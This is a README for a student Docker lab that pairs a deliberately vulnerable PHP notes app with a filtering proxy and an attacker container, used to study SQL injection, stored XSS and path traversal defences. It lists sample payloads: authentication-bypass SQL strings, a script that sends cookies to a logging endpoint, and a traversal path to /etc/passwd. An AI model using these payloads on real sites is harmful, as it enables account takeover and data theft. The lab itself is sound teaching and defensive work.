# QuickNotes - Vulnerability Demonstration & Mitigation via Docker

This project demonstrates how to secure a vulnerable web application using a proxy-based protection mechanism. The setup includes a vulnerable service, a proxy filter, and an attacker node, all orchestrated with Docker.

## Architecture

The project includes three Docker containers:

- **vuln_web**: A PHP-based web application with known vulnerabilities.
- **proxy**: A Python-based HTTP proxy that filters and blocks SQLi, XSS, and path traversal attacks.
- **attacker**: An interactive node used to simulate and test exploits against the vulnerable web app.

## Vulnerabilities Demonstrated

- **SQL Injection (SQLi)**: Allows bypassing authentication using inputs like:
  - `' OR '1'='1`
  - `' OR 1=1--`
  - `' OR 1=1 LIMIT 1 OFFSET 1--` (to target a second user)
- **Stored Cross-Site Scripting (XSS)**: Allows injecting scripts through the bug report system, e.g.:
  - `<script>fetch('http://localhost:8000/log?cookie='+document.cookie);</script>`
- **Path Traversal**: Exploit a flaw in `note.php` that allows reading arbitrary files by manipulating the filename:
  - `../../../../etc/passwd`

TODO ADD OTHER EXAMPLES

## Features

- Dynamic filter toggling at runtime via `/config` endpoint on the proxy
- All attacks are demonstrated via the `attacker` container 

## Setup Instructions

### Requirements

- Docker
- Docker Compose
- GNU Make

### Commands

| Command                   | Description                                           |
|---------------------------|-------------------------------------------------------|
| `make up`                 | Builds and starts `vuln_web` and `proxy`              |
| `make interactive-attack` | Starts the attacker container with interactive CLI    |
| `make attack`             | Starts the attack                                     |
| `make down`               | Stops all containers and deletes volumes + notes      |
| `make restart`            | Restarts everything from a clean state                |
| `make enable-filters`     | Enables SQLi, XSS, and path traversal filters         |
| `make disable-filters`    | Disables all security filters                         |
| `make check-config`       | Prints current active filters from the proxy          |

## Access

- Web Application: [http://localhost:8888]

## Author

- Student: **Anna Scarzella**
- Professor: [@auino](https://github.com/auino)